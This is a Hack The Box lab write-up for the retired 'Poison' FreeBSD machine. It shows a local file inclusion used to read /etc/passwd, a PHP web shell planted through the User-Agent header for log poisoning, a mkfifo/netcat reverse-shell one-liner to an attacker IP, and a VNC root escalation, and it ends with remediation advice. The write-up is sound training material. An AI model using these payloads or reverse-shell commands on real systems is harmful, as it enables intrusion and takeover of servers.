# Hack The Box — Poison

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** FreeBSD
**Target IP:** 10.10.10.84
**Skills:** Local File Inclusion (LFI) in a parameterized file-viewer, iterated/multi-layer base64 decoding, Apache access-log poisoning (User-Agent PHP injection) to escalate LFI to RCE, SSH local port forwarding to reach a localhost-bound VNC server, VNC authentication with a recovered password hash file
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible.

## Summary
Poison centers on a single `browse.php` file-viewer endpoint that's vulnerable to Local File Inclusion, which is exploited two different ways: directly, to recover a password hidden behind thirteen layers of base64 encoding and simply SSH in with it; and — as the box's name hints — via **log poisoning**, turning the same LFI into full remote code execution by injecting PHP into Apache's own access log through a controllable HTTP header. Privilege escalation doesn't require a further exploit at all: a root-owned VNC server is found listening on localhost, and a password-protected archive in the compromised user's own home directory — protected with the same password already recovered — turns out to be exactly the credential needed to authenticate to it directly as root.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 22 | SSH |
| 80 | HTTP (Apache) |

### Web enumeration
The homepage describes itself as a tool for testing PHP scripts, with a submission form that takes a filename and displays its output via:
```
http://10.10.10.84/browse.php?file=<name>
```
Submitting one of the site's own example scripts, `listfiles.php`, returns a directory listing of the same folder — revealing several additional files, most notably **`pwdbackup.txt`**, a name that immediately stands out as worth investigating further.

## Initial Access

**Technique 1: Recovering a thirteen-times base64-encoded password via LFI, used directly for SSH**

Requesting `pwdbackup.txt` through the same `browse.php?file=` parameter returns its contents directly: a large base64 blob preceded by a taunting note that the password is *"encoded at least 13 times."* Decoding iteratively:
```bash
data=$(cat pwd.b64)
for i in $(seq 1 13); do
  data=$(echo $data | tr -d ' ' | base64 -d)
done
echo $data
```
recovers a plaintext password: `Charix!2#4%6&8(0`.

With a password but no known username yet, the same LFI endpoint is repurposed to read `/etc/passwd` directly (URL-encoding the leading slash):
```
http://10.10.10.84/browse.php?file=%2Fetc%2Fpasswd
```
This discloses the system's local accounts, among them `charix` — giving a complete credential pair:
```bash
ssh charix@10.10.10.84
```
*(This direct route gets a shell quickly, but the box's actual intended path — and the one explored in full below, since it's the technique the box's name directly points to — is escalating the LFI itself to full RCE via log poisoning, which is demonstrated independently.)*

**Technique 2 (intended path): Apache access-log poisoning to escalate LFI into remote code execution**

Checking `phpinfo.php` (also reachable via the same file-viewer) confirms remote URL inclusion isn't directly permitted by the PHP configuration — ruling out a simple Remote File Inclusion shortcut and pointing toward **log poisoning** as the way to turn this LFI into code execution instead. The technique's premise: Apache logs every request's details, including attacker-controlled headers like `User-Agent`, into its access log in plaintext; if that same log file can then be *included* via the LFI, any PHP code sitting inside a previously-logged request gets parsed and executed by PHP at inclusion time, since PHP doesn't care what file it's including from as long as the content contains valid `<?php ... ?>` syntax.

Setting the `User-Agent` header to a PHP payload on any request to the site:
```
User-Agent: <?php system($_GET['cmd']) ?>
```
causes Apache to write that exact string into its access log as part of the normal request-logging behavior. Including the log file itself through the LFI then executes it:
```
view-source:http://10.10.10.84/browse.php?file=/var/log/httpd-access.log&cmd=id
```
The command's output appearing in the page response confirms full RCE. Delivering a reverse shell the same way:
```bash
nc -nlvp 9001
```
```
http://10.10.10.84/browse.php?file=/var/log/httpd-access.log&cmd=rm%20/tmp/f;mkfifo%20/tmp/f;cat%20/tmp/f|/bin/sh%20-i%202%3E%261|nc%2010.10.14.16%209001%20%3E/tmp/f
```
This returns a shell as `www-data` — from which the previously-recovered `charix` SSH credentials are used to move to a proper interactive session as that user.

User flag: `[REDACTED]`

## Privilege Escalation

**Technique: Credential reuse to unlock a VNC authentication file, used against a root-owned, localhost-only VNC server**

`charix`'s home directory contains an additional, unexplained file — a password-protected `secret.zip`. The already-recovered user password (`Charix!2#4%6&8(0`) works directly as the archive's password, extracting a file containing largely unreadable extended-ASCII bytes: not a normal text secret, but (as becomes clear shortly) a **VNC password hash file** — VNC's own password format being a fixed-length obfuscated/encrypted blob rather than human-readable text.

Checking listening ports:
```bash
netstat -an | grep LISTEN
```
shows ports **5801** and **5901** bound only to `127.0.0.1` — both standard **VNC** ports (5901 for the RFB protocol itself, 5801 for VNC's optional Java/web viewer). Confirming the owning process:
```bash
ps -aux | grep vnc
```
shows it running as **root** — meaning any successful VNC authentication to this service lands directly in a root-privileged graphical session, with no further escalation needed beyond getting access to the service itself.

Because the VNC server is bound only to loopback, it isn't reachable directly from outside the box; an SSH **local port forward** tunnels a local port through the existing SSH session to reach it:
```bash
ssh -L 5901:127.0.0.1:5901 charix@10.10.10.84
```
With the port now reachable locally, the extracted password file is used directly to authenticate — VNC's `-passwd` option accepts exactly this kind of pre-obfuscated password file rather than requiring the plaintext:
```bash
vncviewer -passwd secret 127.0.0.1:5901
```
This connects successfully, landing a full graphical desktop session running as **root**.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Local File Inclusion in `browse.php` | The `file` parameter was passed directly into a file-read/include operation with no path restriction | Resolve and canonicalize requested paths, then validate against an explicit allow-list of permitted files; never allow arbitrary absolute paths or traversal sequences |
| Weakly obfuscated (not encrypted) password storage | `pwdbackup.txt` used repeated base64 encoding as if it were security, when base64 provides no actual confidentiality | Never treat encoding as encryption; store credentials using proper secrets management with real access control |
| Log poisoning (LFI escalated to RCE) | Apache logged attacker-controlled header data verbatim, and that same log file was includable via the LFI | Fix the underlying LFI (see above) — log poisoning is only exploitable because of it; additionally, avoid serving or including raw log files from any web-reachable path |
| Root-privileged VNC server, password reused from the OS account | VNC ran as root and its password file was protected with the same password as a regular user account, reachable once that account was compromised | Never run VNC (or any remote-access service) as root; use unique, independent credentials for VNC rather than reusing an OS account password; restrict VNC to a dedicated non-privileged session |

## Tools Used
- Nmap
- Gobuster/dirb (LFI target discovery, though most paths came from `listfiles.php` itself)
- Burp Suite (User-Agent header manipulation for log poisoning)
- Netcat
- SSH (local port forwarding)
- TigerVNC / `vncviewer`
